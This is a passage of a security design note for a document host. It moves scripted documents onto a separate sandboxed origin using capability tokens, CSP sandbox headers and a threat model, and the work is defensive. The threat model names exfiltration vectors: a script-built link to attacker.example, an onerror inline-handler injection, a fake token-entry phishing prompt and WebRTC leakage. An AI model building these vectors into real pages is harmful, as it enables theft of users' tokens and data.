     `404`** a missing/private-to-anonymous doc gives. **Never `401`, no
     existence oracle.**
  4. **After** the gate passes, check `If-None-Match` (`ifNoneMatchSatisfied` in
     `src/conditional.ts`) → `304` if matched (preserving the no-oracle
     ordering), then stream from R2 (prepending `READER_THEME_PREFIX` for
     `source_format === "markdown"`). Never emit `x-doc-current-version` on the
     content branch (it is a credentialed writer preflight header only).

- **`GET /d/:id/v/:n/raw` (operator historical version — public OR private):**
  1. Validate `PUBLIC_ID_RE` and positive integer `n`.
  2. Require `?t=`. Verify HMAC, `pv === 1`, `s === "version"`, `exp > now`,
     `d === public_id`, and `v === n`. Any failure → opaque `404`. *(Always
     required — even when `doc.visibility === "public"` — because historical and
     unpromoted versions of public documents are operator-only under issue #43.)*
  3. D1 lookup for `(public_id, version_no = n)` with `d.revoked_at IS NULL`.
     Missing or revoked → opaque `404`.
  4. `If-None-Match` → `304` check, then stream from R2 (with Markdown theme
     prefix if `source_format === "markdown"`).

What the token does **not** grant: no write, no operator authority, no bypass of
existence/`revoked_at`, and no bypass of `published_ver` on public docs. It is
strictly a time-boxed read capability for one doc-version's bytes on the content
origin — a capability URL, matching the model
[`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)
§4 already uses for `public_id`/`slug`.

## 7. Render flow, end to end

Two-domain mode, operator viewing a **private** scripted doc:

1. Browser → `GET https://slopcafe.com/d/:id` (top-level shell, app origin).
   Operator's `awh_session` cookie present → `authenticateOperatorRequest` →
   operator.
2. `canRead(operator, doc)` → true. Shell handler mints a `"live"` capability
   token (§6) because `doc.visibility === "private"`, pinned to
   `servedVersion(row)`.
3. Shell HTML returned with
   `<iframe sandbox="…" src="https://slopcafe.tech/d/:id/raw?t=<token>" referrerpolicy="no-referrer">`,
   `SHELL_CSP` allowing `frame-src https://slopcafe.tech` (§8),
   `Cross-Origin-Opener-Policy: same-origin`, and a visible "Scripted document"
   marker in the shell chrome when the served version is scripted. Sandbox flags
   are derived from the **served version's** script profile (`allow-scripts`
   only in v1 when rung 3 is on and that version's profile is scripted; static
   `SANDBOX` otherwise — §9).
4. Browser loads the iframe → `GET https://slopcafe.tech/d/:id/raw?t=…`
   (content origin; **no cookie** flows here). `withContentOrigin` exact-matches
   the `CONTENT_ORIGIN` host and dispatches to `contentHandler` (bypassing
   OAuth/CORS). Handler verifies revoke + token (§6), reads the served version's
   script profile, and serves the bytes with `frame-ancestors
   https://slopcafe.com`, `COMMON_HEADERS`, and the matching `RAW_CSP` including
   the CSP `sandbox` directive (`sandbox allow-scripts` for scripted, `sandbox
   allow-popups allow-popups-to-escape-sandbox` for static).
5. The scripted version runs in an opaque-origin frame on `slopcafe.tech`
   (enforced by both the iframe `sandbox` attribute and the HTTP CSP `sandbox`
   header): no app cookies, no app DOM, no `fetch`/XHR/`WebSocket` under
   `connect-src 'none'` (plus `webrtc 'block'` where supported), and no popups
   or sandbox break-out in v1.
6. On a **static** version, if the user clicks a cross-document link
   `<a href="/s/other-doc">` (or `/d/<id>/manage`, `/d/<id>/v/<n>`, `/docs/…`,
   which sanitizer v1.6/v1.7 tagged `target="_blank" rel="noopener noreferrer"`),
   the new tab hits `https://slopcafe.tech/s/other-doc`, receives a syntactic
   `302` to `https://slopcafe.com/s/other-doc`, and opens normally on the app
   origin. (On a **scripted** version in v1, `allow-popups` is off by design;
   see §9.)

The other three app-origin shells behave symmetrically:

- **Public `/d/:id` and `/s/:slug`:** identical minus step 2's mint and `?t=`
  (tokenless `https://slopcafe.tech/d/:id/raw`, serving `published_ver`).
- **Homepage `/` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID`):** always public,
  embeds tokenless `https://slopcafe.tech/d/${homepageId}/raw` under two-domain
  `SHELL_CSP`.
- **Historical version `/d/:id/v/:n` (`serveVersionShell`):** operator-only;
  always mints a `"version"` token (for both public and private docs) and embeds
  `https://slopcafe.tech/d/:id/v/:n/raw?t=<token>`.

Single-domain mode collapses all four shells back to today's same-origin `/raw`.

## 8. The two-sided CSP handshake (and scripted `RAW_CSP`)

Cross-origin embedding requires *both* origins to opt in, so two CSP edits move
together and only in two-domain mode (parameterized builders in
`src/serve-policy.ts`, replacing bare static strings when `CONTENT_ORIGIN` is
set):

- **Shell page (app origin, `SHELL_CSP`):**
  Today's verbatim policy is:
  ```
  default-src 'none'; script-src 'self'; style-src 'unsafe-inline';
  frame-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
  ```
  In two-domain mode, `frame-src 'self'` becomes
  `frame-src https://slopcafe.tech` (built from `CONTENT_ORIGIN`). `script-src
  'self'` (for `/shell.js`) and every other directive stay untouched.
- **Content `/raw` (content origin, `RAW_CSP`):**
  Today's verbatim static policy is:
  ```
  default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline' data:;
  font-src 'self' data:; frame-ancestors 'self'; base-uri 'none'; form-action 'none'
  ```
  In two-domain mode, `frame-ancestors 'self'` becomes
  `frame-ancestors https://slopcafe.com` (built from `APP_ORIGIN`, exact, no
  wildcard), **and every content-origin `/raw` response must carry a CSP
  `sandbox` directive**:
  - **Static versions on `slopcafe.tech`:** add
    `sandbox allow-popups allow-popups-to-escape-sandbox` (matching the shell's
    static iframe `SANDBOX` so clicked `target="_blank"` links still open tabs,
    while forcing an opaque origin `null` with no scripts if navigated directly
    at top level).
  - **Scripted versions on `slopcafe.tech`:** add `sandbox allow-scripts` (no
    `allow-same-origin`, no `allow-popups*` in v1).
  Because `frame-ancestors` governs framing only and does **not** block
  top-level navigation, relying solely on the shell's `<iframe sandbox="…">`
  attribute would allow a user (or escaped popup) who opens
  `https://slopcafe.tech/d/:id/raw` directly to run a scripted version in the
  real origin `https://slopcafe.tech` — sharing `localStorage`/cookies across
  every scripted doc and gaining same-origin DOM access to any other doc opened
  via `window.open`. Sending the `sandbox` directive in the HTTP CSP header
  closes that gap unconditionally (and optional `Sec-Fetch-Dest` gating —
  returning `404` when `Sec-Fetch-Dest` is present and not `iframe` — is
  available as defense-in-depth; see open decision #5).
- **Scripted `RAW_CSP` (derived from the served version's profile):**
  Under `default-src 'none'` with no `script-src`, browsers block all script
  execution even when the iframe carries `allow-scripts`. For **scripted
  versions only** (when rung 3 is on and the served version's profile is
  scripted), `RAW_CSP`:
  - adds `script-src` matching Kyle's decision on inline/module/eval scripts
    (the baseline self-contained choice is `script-src 'unsafe-inline'`, keeping
    external script hosts blocked; `'unsafe-eval'` / `wasm-unsafe-eval` /
    external CDNs stay off unless explicitly chosen);
  - adds explicit `connect-src 'none'` (blocking `fetch()`, `XMLHttpRequest`,
    `WebSocket`, `EventSource`, and `navigator.sendBeacon()` — **not** total
    exfiltration; see §13 for residual channels) — or Kyle's chosen network
    policy;
  - adds `webrtc 'block'` where supported (blocking WebRTC ICE/STUN/DNS
    exfiltration in supporting engines; residual risk on non-supporting engines
    is tracked in §13);
  - **drops `'self'` from `img-src` and `font-src`** (`img-src data:; font-src
    data:`) so scripted versions cannot issue subresource requests back to
    `slopcafe.tech`;
  - sets `sandbox allow-scripts` (no `allow-same-origin`, no `allow-popups*` in
    v1);
  - leaves `worker-src 'none'`, `child-src 'none'`, `object-src 'none'` denied
    by `default-src 'none'`.
  Static versions **never** receive `script-src` even in two-domain mode.
- **App-origin HTML `Cross-Origin-Opener-Policy`:**
  Send `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML pages
  (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, and the
  document shells) as defense-in-depth isolating browsing context groups from
  any cross-origin popup.
- **Subresource `'self'` note:** on static versions, `img-src 'self' data:` and
  `font-src 'self' data:` already carry `data:` (and `style-src 'unsafe-inline'
  data:` supports `<style>` blocks since sanitizer v1.4,
  [`style-support-design.md`](style-support-design.md)). On scripted versions,
  `'self'` is dropped (`img-src data:; font-src data:`). In a sandboxed frame
  without `allow-same-origin` (opaque origin), `data:` works unconditionally;
  if the proposed curated font library ([`font-support-design.md`](font-support-design.md))
  later ships `/fonts/*`, those static font routes would either also be exposed
  on `slopcafe.tech` or explicitly allowlisted in `font-src`.

`COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy: no-referrer`,
`X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`) remain on every
`/raw` response so `?t=` tokens never leak via `Referer` and revocations take
effect immediately. In single-domain mode both framing directives collapse back
to `'self'` and nothing changes.

## 9. The JS-support gate (sandbox flags)

Today's static `SANDBOX` (`src/serve-policy.ts`) is **not** empty:

```ts
export const SANDBOX = "allow-popups allow-popups-to-escape-sandbox";
```

The two most dangerous flags stay off: no `allow-scripts`, no
`allow-same-origin`, and no `allow-top-navigation*`.

When scripts are enabled for a served version:

- **Add `allow-scripts`; NEVER add `allow-same-origin` — enforced in BOTH the
  iframe attribute AND the response CSP `sandbox` directive.** Keeping
  `allow-same-origin` off forces an **opaque origin** (`null`): no cookies, no
  `localStorage`/`IndexedDB` sharing with any other document on `slopcafe.tech`,
  and no DOM access to the parent shell. Enforcing `sandbox` in the HTTP CSP
  header as well (§8) guarantees the same opaque origin even when someone
  navigates directly to `https://slopcafe.tech/d/:id/raw` outside the shell. We
  never combine `allow-scripts` with `allow-same-origin` (which lets a frame
  strip its own sandbox attribute).
- **Drop popups on scripted frames in v1 (recommendation, not a coin-flip):**
  `src/serve-policy.ts` justifies `allow-popups allow-popups-to-escape-sandbox`
  on static frames on the ground that *"no `allow-scripts` ⇒ no programmatic
  `window.open`; the ONLY way to spawn a popup is a real user click on an
  anchor."* That justification breaks the moment `allow-scripts` turns on:
  `rel="noopener noreferrer"` is injected by the sanitizer on `<a>` anchors
  **only** (`sanitizer/src/lib.rs`), **not** on a script's `window.open()`.
  Under `allow-scripts allow-popups allow-popups-to-escape-sandbox`, a script's
  `window.open()` retains a `WindowProxy` handle to the unsandboxed popup and
  can re-navigate it later. Combined with `<input>` (decision #1), a scripted
  doc rendered under the `slopcafe.com` address bar can display a fake "paste
  your operator token" prompt and exfiltrate the typed value in a popup URL on
  the next click. **Recommendation for v1:** scripted frames get
  **`sandbox="allow-scripts"` only** (matching CSP `sandbox allow-scripts`, no
  `allow-popups`, no `allow-popups-to-escape-sandbox`), paired with a visible
  **"Scripted document" marker** in the shell chrome (`src/serve-shell.ts`) and
  `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (`/login`,
  `/authorize`, `/admin/console/*`, `/d/:id/manage`, shells).
- **Per-version script profile (recommended over per-document).** Because `H`
  is sanitized at **write time per version** (`src/document-write.ts`), storing
  a mutable `documents.allow_scripts` boolean breaks down: flipping the flag
  after a write does nothing useful (stored `H` was already stripped off→on, or
  remains script-bearing on→off), `published_ver` and `current_ver` can differ
  in profile, and both `POST /admin/restore` (`src/backup.ts`) and the
  identical-write no-op collapse (`updateDocumentCore`) key on the write-time
  sanitize step. Instead:
  - Record the profile on **`versions`** (e.g., `versions.script_profile TEXT
    NOT NULL DEFAULT 'static' CHECK (script_profile IN ('static', 'scripted'))`,
    paralleling `versions.source_format` from migration `0003`).
  - Derive the iframe `sandbox` attribute and `RAW_CSP` (both in the shells and
    on `/raw` + `/v/:n/raw`) from the **served version's** profile
    (`v.script_profile` via `SERVED_VER_SQL` for live renders, and `version_no
    = ?` for `/v/:n`). Least privilege: static versions keep static `SANDBOX`
    and scriptless `RAW_CSP` even when rung 3 is on, and a historical or
    promoted static version stays static even if a newer draft is scripted.
  - Treat changing a document's profile as a **content write** (minting a new
    version re-sanitized from source `S` through the target profile).
  - Include `script_profile` in `updateDocumentCore`'s **identical-write no-op
    collapse key** (alongside `source_sha256`, `sanitizer_v`, `source_format`,
    title, description, tags, slug), so re-pushing identical source `S` under a
    different profile writes a new version rather than collapsing.
  - Who may select the scripted profile (**operator-only recommended for v1**,
    like `visibility`/`promote`) is tracked under open decision #3.
- **Authoring/sanitizer layer (issue #3):** widening the Rust/WASM sanitizer
  allowlist for scripted versions — `<script>`, interactive elements like
  `<button>`/`<input>`/`<select>`/`<textarea>`/`<canvas>`, while keeping `on*=`
  attributes stripped (recommended) — must be a separate profile
  (`sanitize_scripted`) with its **own** version stamp (e.g.,
  `ammonia-scripted-v1.0` stored in `versions.sanitizer_v`) rather than bumping
  the static `sanitizer_version()` (`ammonia-v1.8`). Keeping static `sanitize()`
  and static `sanitizer_version()` unchanged avoids triggering one spurious new
  version on every existing static document's next identical re-push.

## 10. Boundaries & surface interactions (cookies, REST/CORS, MCP, MCP Apps)

### Cookie & principal boundary

`slopcafe.tech` is **anonymous by construction**: a different registrable domain
from `slopcafe.com`, so neither `awh_session` nor `awh_csrf` (both host-only,
`SameSite=Lax`, set by `src/session.ts`) can reach it. The content origin cannot
authorize a private or historical read on its own; the only thing that
authorizes one is a capability token minted after an app-origin `canRead` or
`authenticateOperatorRequest` pass. The two facts compose: there is no path by
which `slopcafe.tech` over-discloses relative to `slopcafe.com`.

### Agent & programmatic REST/CORS surfaces

All credentialed machine surfaces stay on `slopcafe.com`, untouched:

- Agent/operator reads: `/d`, `/d/search`, `/d/pack`, `/d/:id/text`,
  `/s/:slug/text`, `/d/:id/source`, `/d/:id/links`, plus Bearer-authenticated
  `GET /d/:id`, `GET /s/:slug`, `GET /d/:id/raw`, and `GET /d/:id/v/:n/raw`
  (including `CORS_ALLOWED_ORIGINS` bearer-only cross-origin access for web
  operator clients like Flutter Web — `src/cors.ts` never emits
  `Access-Control-Allow-Credentials`).
- Write/curation/admin surfaces: `POST /d`, `PUT /d/:id`, `DELETE /d/:id`,
  `PUT /d/:id/{tags,status}`, `/admin/*`, `/d/:id/manage`, `/mcp`.
- App Links / Universal Links (`/.well-known/assetlinks.json`,
  `/.well-known/apple-app-site-association`) stay on `slopcafe.com` (mobile apps
  intercept `/d/…` and `/s/…` links on the app domain, never `slopcafe.tech`).
- **Text derivation, FTS5, and Vectorize:** `sanitizer/src/markdown.rs` already
  skips `<script>`, `<style>`, and `<noscript>` subtrees (`"script" | "style" |
  "noscript" => {}`), so `/text`, `read_document format:"markdown"`, FTS5
  search, and Vectorize chunk embeddings will not ingest raw JavaScript source.
  *(Trade-off: scripted versions whose visible content is constructed
  dynamically by JS will produce empty or sparse text in `/text`, FTS5,
  Vectorize, and context packs — see open decision #6.)*
- **Backup & restore (`src/backup.ts`, issue #9):** `POST /admin/restore`
  re-renders every live version's `H` from retained source `S`. Once scripted
  versions exist, `BackupRecordSchema` (`src/contract.ts`) and `src/backup.ts`
  must serialize and replay each **version's** `script_profile` so restore
  re-sanitizes every version through its own matching profile rather than
  silently stripping scripts (or enabling scripts on static versions).
- **Advisories & audit (`src/advisories.ts`, `src/audit.ts`):** `advisories.ts`
  currently reports `<script>` and form/button elements as stripped; scripted
  writes need matching advisory rules. Any operator-gated scripted write or
  profile change should emit an `audit_events` row (never logging capability
  tokens).

### MCP & MCP Apps (`docs/design/mcp-apps-design.md`)

All eleven MCP tools (`src/mcp.ts`, `src/mcp-tools/*.ts`, gated via
`src/mcp-toolset.ts`) stay on `slopcafe.com/mcp`, and every `url` returned by
MCP tools (`https://slopcafe.com/d/:id`) stays on the app origin.

**Critical guardrail for `view_document` (MCP Apps, SEP-1865):**
`view_document` (opt-in via `?toolset=full` or `?tools=`, excluded from
`DEFAULT_MCP_TOOLS` since 2026-09-06; post-publish previews on write tools were
withdrawn the same day) delivers sanitized `H` in `structuredContent` to
`src/mcp-app-template.html`. That template runs inside the MCP host's iframe
(with `script-src 'unsafe-inline'` so its own JSON-RPC `postMessage` bridge can
run) and renders `H` in a nested `<iframe id="doc" sandbox="allow-same-origin">`
(no `allow-scripts`), with a **shadow-root degraded fallback** (`#doc-fallback`)
if `srcdoc` fails. As [`mcp-apps-design.md`](mcp-apps-design.md) states, that
fallback's safety rests on **"sanitized H is script-free by construction."**

If a scripted version's stored `H` reaches `view_document`:
- In the nested `srcdoc` iframe (`sandbox="allow-same-origin"`, scripts off),
  scripts will not run anyway, leaving interactive docs broken inline.
- In the shadow-root fallback (`#doc-fallback`, populated via
  `fallbackShadow.innerHTML = html`), `<script>` elements inserted via
  `innerHTML` do **not** execute per HTML5, **but `on*=` inline event handlers**
  (e.g., `<img src=x onerror=…>`, as `src/mcp-app-template.html`'s own comment
  notes) **do** execute inside the template's own context with full access to
  the authenticated `postMessage` bridge (`ui/open-link`, proxied `tools/call`).

That behavior is both a strong reason to **keep `on*=` attributes stripped** in
decision #1 (requiring `<script>` + `addEventListener`) and why **scripted
versions must never reach `#doc-fallback`** (nor rely on MCP Apps to execute
document JS). The `view_document` guardrail lands in **PR 3** (before any door
can write scripted versions in PR 4): when a requested version's profile is
scripted, `view_document` must either (a) return a metadata-only/degraded state
telling the template to render a card with "Open on the web"
(`https://slopcafe.com/d/:id`), or (b) pass the document through the static
sanitizer before emitting it to `view_document` with a banner noting scripts run
on the web.

## 11. wrangler / DNS / TLS (`slopcafe.tech`)

In gitignored `wrangler.toml` (modeled in `wrangler.toml.example`):

```toml
workers_dev = false
preview_urls = false

routes = [
  { pattern = "slopcafe.com",  custom_domain = true },
  { pattern = "slopcafe.tech", custom_domain = true },
]
```

Checks verified for `slopcafe.tech` (`.tech` gTLD on Cloudflare):

- **Zone & DNS:** Onboard `slopcafe.tech` into the same Cloudflare account
  (nameservers pointed at Cloudflare). **Apex record only, no wildcard DNS** —
  SOLO deliberately drops PLATFORM's per-document subdomains
  ([`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)
  §7.1). `custom_domain = true` auto-provisions the Worker apex DNS record (no
  manual A/AAAA/CNAME) and auto-issues the Universal SSL edge certificate for
  `slopcafe.tech` (no Advanced Certificate Manager needed).
- **TLS, Always Use HTTPS & HSTS preload (important for `.tech`):** Unlike
  `.dev` or `.app`, `.tech` is **not** on the browser HSTS preload list, and a
  Cloudflare custom domain answers plain `http://` by default until switched off
  (see [`../cloudflare-setup.md`](../cloudflare-setup.md)). Because `?t=`
  capability tokens travel in the `slopcafe.tech` iframe URL, **SSL/TLS → Edge
  Certificates → Always Use HTTPS** **must** be enabled on the `slopcafe.tech`
  zone independently of `slopcafe.com`, and **HSTS with `preload` eligibility**
  (`max-age=31536000; includeSubDomains; preload`, submitted to the browser HSTS
  preload list) is **recommended** so even an initial plain `http://` request
  cannot leak `?t=` before the redirect.
- **Single canonical app origin (`www`):** `frame-ancestors https://slopcafe.com`
  matches one exact origin. If `www.slopcafe.com` is also hosted, redirect it
  to `https://slopcafe.com` at Cloudflare's edge rather than serving shells on
  `www`, or `frame-ancestors` will refuse to embed `slopcafe.tech` inside
  `www.slopcafe.com`.
- **Separate Cloudflare zone controls & retiring `workers.dev` / preview URLs:**
  `slopcafe.tech` is its own zone, so WAF, rate-limiting, and TLS settings do
  not inherit from `slopcafe.com` — provision WAF/rate-limit rules on the new
  zone explicitly (open decision #10). `wrangler.toml.example` ships
  `workers_dev = true` for zero-DNS onboarding; production two-domain deploys
  **must** set both `workers_dev = false` and `preview_urls = false` so
  `*.workers.dev` and Worker preview URLs cannot act as unprotected third hosts,
  backed by `withContentOrigin`'s fail-closed exact-host check (§4).
- **Local dev & staging:** `wrangler dev` cannot bind two real domains; exercise
  two-domain mode locally using two distinct loopback hosts (e.g.,
  `http://localhost:8787` and `http://127.0.0.1:8787` — distinct origins in
  browsers, though note cookies on `localhost` vs `127.0.0.1` differ by browser
  and `wrangler dev` can also be tested via `Host` headers in E2E scripts) and
  verify real cross-site cookie isolation on a staging custom-domain pair before
  enabling rung 3 in production.

## 12. Seams summary (files this touches when built)

- `src/env.ts` + `wrangler.toml.example` (and local `wrangler.toml`) —
  `APP_ORIGIN`, `CONTENT_ORIGIN`, `ALLOW_DOCUMENT_SCRIPTS`, `CAP_EPOCH` vars.
- `src/content-origin.ts` (new, pure leaf) — single-reader config helpers
  (`appOrigin`, `contentOrigin`, `allowDocumentScripts`, `capEpoch`), config
  ladder enforcement, and URL builders (`rawSrc`, `versionRawSrc`).
- `src/content-cap.ts` (new, pure leaf) — `mintContentCap` / `verifyContentCap`
  reusing `hmacSha256Hex` + `timingSafeEqual` from `src/auth.ts`, unit-tested
  like `src/conditional.ts` and `src/session.ts`.
- `src/index.ts` — outermost `withContentOrigin` wrapper outside `wrapWithOAuth`
  and `withCors` (sharing `withHeadSupport` on the content branch), exact-matching
  `APP_ORIGIN` and `CONTENT_ORIGIN` hosts and returning opaque `404` for unknown
  hosts, plus non-secret content-origin diagnostics in `/healthz`.
- `src/serve-policy.ts` — parameterized CSP/sandbox builders (`shellCsp(env)`,
  `rawCsp(env, { scripted })` emitting CSP `sandbox` on every content-origin
  `/raw` response plus `script-src`, explicit `connect-src 'none'`, `webrtc
  'block'`, and `data:`-only `img-src`/`font-src` on scripted versions,
  `iframeSandbox({ scripted })` returning `"allow-scripts"` only in v1), and
  `Cross-Origin-Opener-Policy: same-origin` for app-origin HTML, keeping static
  defaults byte-identical when `CONTENT_ORIGIN` is unset.
- `src/serve-shell.ts` — update all shells (`serveHomepage`, `serveShell`,
  `serveVersionShell`, `renderShell`) to read the **served version's** script
  profile, emit dynamic `SHELL_CSP`, COOP, content-origin iframe `src` (with
  minted capability token for private docs and all historical versions),
  per-version `sandbox` attribute, and the visible "Scripted document" chrome
  marker when scripted.
- `src/serve.ts` — update `serveBySlug` shell iframe `src` + per-version
  profile; add content-branch `serveContentRaw` / `serveContentVersionRaw`
  (enforcing `SERVED_VER_SQL`, capability-token verification serving exact
  version `v`, CSP `sandbox` header, `If-None-Match` after gate, and Markdown
  theme prefix) and syntactic `302` redirects for `/s/*`, `/docs*`, and `/d/*`
  not ending in `/raw`; restrict app-origin `/raw` in two-domain mode to
  Bearer-authenticated API reads only.
- `migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
  `src/advisories.ts`, `src/document-write.ts`, `src/contract.ts`,
  `src/backup.ts`, `src/audit.ts`, `src/mcp-tools/view-document.ts`,
  `src/mcp-app-template.html`, `openapi.json` — per-version
  `versions.script_profile`, scripted sanitizer profile (`sanitize_scripted`)
  with its own version stamp (leaving static `sanitizer_version()` untouched),
  profile in `updateDocumentCore`'s no-op collapse key, advisories, per-version
  backup/restore preservation, audit events, and the MCP Apps `view_document`
  guardrail (landed in PR 3 before any door can write scripted versions).
- `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
  `src/console.ts`, `src/mcp-tools/*` — opt-in write controls (per Kyle's
  authority decision) and `Cross-Origin-Opener-Policy: same-origin` on
  app-origin HTML pages.
- Docs sync at build time: `docs/security-model.md`, `docs/http-api.md`,
  `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
  `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §5/§7,
  `CLAUDE.md`, `README.md`, this note's status flip, and `npm run build:docs`.

## 13. Threat model

- **Capability-URL exposure.** The `?t=` token is a bearer capability for its
  TTL — anyone who obtains it reads that doc-version until it expires. Bounded
  by the short TTL (~5 min), `Referrer-Policy: no-referrer` (no referer leak),
  `Always Use HTTPS` + recommended HSTS `preload` on `slopcafe.tech` (no
  cleartext transit), and the token living in an iframe `src` (not the
  address-bar top-level URL).
  *Operational caveat:* if Cloudflare Workers Logs (`[observability]`,
  `wrangler.toml.example`) are enabled, Cloudflare automatically logs the
  request line including query strings (`?t=…`). Those logs stay inside the
  operator's own Cloudflare account, and the short TTL bounds exposure; never
  add application-level `console.log` calls that echo request URLs or tokens.
- **Top-level `/raw` isolation.** `frame-ancestors` does not stop top-level
  navigation to `https://slopcafe.tech/d/:id/raw`. Every content-origin `/raw`
  response therefore emits a CSP `sandbox` directive (`sandbox allow-scripts`
  for scripted versions, `sandbox allow-popups allow-popups-to-escape-sandbox`
  for static versions), forcing an opaque origin (`null`) even outside the
  shell — preventing shared `localStorage`/cookies or same-origin `window.open`
  DOM access between documents on `slopcafe.tech`. Optional `Sec-Fetch-Dest`
  gating (404 when present and not `iframe`) can be layered on top (open
  decision #5).
- **Unknown-host fail-closed.** In two-domain mode, `withContentOrigin`
  exact-matches `APP_ORIGIN` and `CONTENT_ORIGIN` hosts and returns opaque
  `404` for everything else, backed by `workers_dev = false` and
  `preview_urls = false` so `*.workers.dev` and preview URLs never expose the
  app stack.
- **Revocation still gates.** Both `/d/:id/raw` and `/d/:id/v/:n/raw` on the
  content branch check D1 existence + `revoked_at IS NULL` before serving bytes
  (§6), so a revoke kills a leaked token immediately — the token authorizes
  *visibility/history*, never *existence*.
- **Publication boundary (#43) still holds.** Public `/d/:id/raw` on
  `slopcafe.tech` resolves through `SERVED_VER_SQL` (`published_ver`) and
  ignores `?t=`; `/d/:id/v/:n/raw` always requires an operator-minted
  `"version"` token even for public documents. An agent write to a public
  document still cannot reach anonymous readers without operator promotion.
- **No existence oracle.** Every failure on the content origin (missing doc,
  revoked doc, absent version row, no token, bad/expired/wrong-doc/wrong-scope
  token) returns the same opaque `404`. `If-None-Match` → `304` runs strictly
  *after* the gate.
- **No OAuth/API/CORS surface on `slopcafe.tech`.** Because `withContentOrigin`
  sits outside `wrapWithOAuth` and `withCors`, the content domain exposes zero
  OAuth endpoints, zero MCP routes, and zero CORS preflights.
- **MCP Apps bridge isolation.** Scripted versions never reach
  `src/mcp-app-template.html`'s shadow-root fallback (`#doc-fallback`), and the
  guardrail lands in PR 3 before any door can write scripted versions (plus
  keeping `on*=` stripped in decision #1 removes the `innerHTML` execution
  vector outright).
- **What the isolation buys.** A scripted version on `slopcafe.tech` runs in an
  opaque origin (`null`, enforced by both iframe attribute and response CSP
  `sandbox`) on a distinct registrable domain, with no app cookies, no app DOM,
  no `fetch`/XHR/`WebSocket`/`EventSource`/`sendBeacon` under `connect-src
  'none'`, no subresource loads from `slopcafe.tech` (`img-src data:; font-src
  data:`), no popups in v1, and no sandbox break-out.
- **Residual exfiltration & phishing channels on scripted docs.**
  `connect-src 'none'` does **not** mean "zero exfiltration":
  1. *WebRTC (STUN/DNS):* `connect-src 'none'` does not govern WebRTC;
     `webrtc 'block'` closes it in supporting engines, leaving residual
     STUN/DNS exposure on browsers that do not enforce `webrtc 'block'`.
  2. *Popups / `window.open`:* closed in v1 by dropping `allow-popups` and
     `allow-popups-to-escape-sandbox` on scripted frames (`sandbox="allow-scripts"`
     only). If ever re-enabled, a script's `window.open()` retains a handle to
     an unsandboxed popup (unlike sanitized `<a>` anchors) and can both
     exfiltrate data in the URL and re-navigate the popup to a phishing target.
  3. *User-clicked or copied script-built links:* a script can dynamically
     build `<a href="https://attacker.example/?d=…">`; even without popups, a
     user who middle-clicks, Cmd/Ctrl-clicks, or copies and opens that link
     carries the URL payload out.
  4. *Self-token visibility (`location.href`):* a script running in
     `/d/:id/raw?t=<token>` can read its own `?t=` query parameter from
     `location.href`. That grants nothing beyond the doc-version it is already
     executing inside (for its ~5 min TTL), and requires one of the channels
     above to leave the frame.
  5. *UI spoofing under the app address bar:* a scripted doc renders inside the
     `slopcafe.com` shell; mitigated by the visible "Scripted document" shell
     marker, no popups in v1, and `Cross-Origin-Opener-Policy: same-origin` on
     app-origin HTML pages.
- **What it does not buy.** Browser 0-days in the sandbox/CSP implementation
  remain out of scope (same non-guarantee as [`../security-model.md`](../security-model.md)).
  The content domain is defense-in-depth on top of the sandbox, not a
  replacement.

## 14. Single-domain degradation (the default)

With `CONTENT_ORIGIN` unset every branch above collapses: `withContentOrigin` is
a pass-through, `rawSrc` returns the same-origin path, both CSP framing
directives stay `'self'`, `SANDBOX` and `RAW_CSP` stay byte-identical to today,
no token is ever minted or checked, and `ALLOW_DOCUMENT_SCRIPTS` is refused. A
deployer who never wants JS never touches any of this — that is the §3
constraint #1 guarantee.

## 15. Relationship to issue #26 and the specs

- **Issue #26 (FE/BE split).** Complementary, not the same work. #26 makes
  **plane 4** (operator/brand UI) optional/forkable; this note relocates
  **plane 2**'s browser bytes to `slopcafe.tech` and keeps them authoritative.
  The shared discipline is the three-plane taxonomy: never let "frontend" leak
  into the content byte path.
- **SOLO spec §5/§7.** Promotes the already-named "single separate content
  domain … the planned next layer" from aspirational to as-built *when this
  ships*. Until then the spec's current-build sentences stay accurate
  (same-origin under sandbox+CSP is the load-bearing wall).
- **PLATFORM spec §7.** This deliberately does **not** adopt PLATFORM's
  per-document origins — flat `slopcafe.tech` apex, doc-vs-doc storage isolation
  is handled by opaque origins enforced by **both** the iframe `sandbox`
  attribute **and** the HTTP CSP `sandbox` directive on every content-origin
  `/raw` response (no `allow-same-origin`), so top-level navigation is isolated
  too and wildcard subdomains are unnecessary in SOLO. The isolation that
  matters is document-bytes-from-the-app-origin.

## 16. Deferred / open questions

*(See also "Open decisions for Kyle" in Status 2026-12 for the decisions
required before implementation slices begin.)*

- **Sanitizer/authoring layer for scripts (issue #3).** This note is the
  *origin/serving* half. Defining the scripted sanitizer profile
  (`sanitize_scripted` — `<script>` rules, interactive form/canvas tags,
  keeping `on*=` stripped) is the companion design that this one unblocks.
- **Per-version profile shape & opt-in authority.** Storing the profile on
  `versions` (`versions.script_profile`, recommended in §9) and gating scripted
  writes as operator-only in v1 (recommended in open decision #3) — confirm
  alongside the authoring design.
- **Token TTL / re-mint UX.** If long-lived open shells with stale iframes prove
  annoying, a tiny same-origin re-mint endpoint (app origin, cookie-gated) could
  refresh the token without a full shell reload. Not needed for v1 of the
  feature.
- **Curated font library interaction (`font-support-design.md`).** If self-hosted
  `/fonts/*` ships alongside two-domain mode, expose those static font routes on
  `slopcafe.tech` (or explicitly allowlist their origin in `font-src`) so
  sandboxed opaque-origin frames can load them.
- **Two-Worker split.** Only if code blast-radius isolation on `slopcafe.tech`
  is later judged worth the duplicated bindings + deploy coordination (§4).
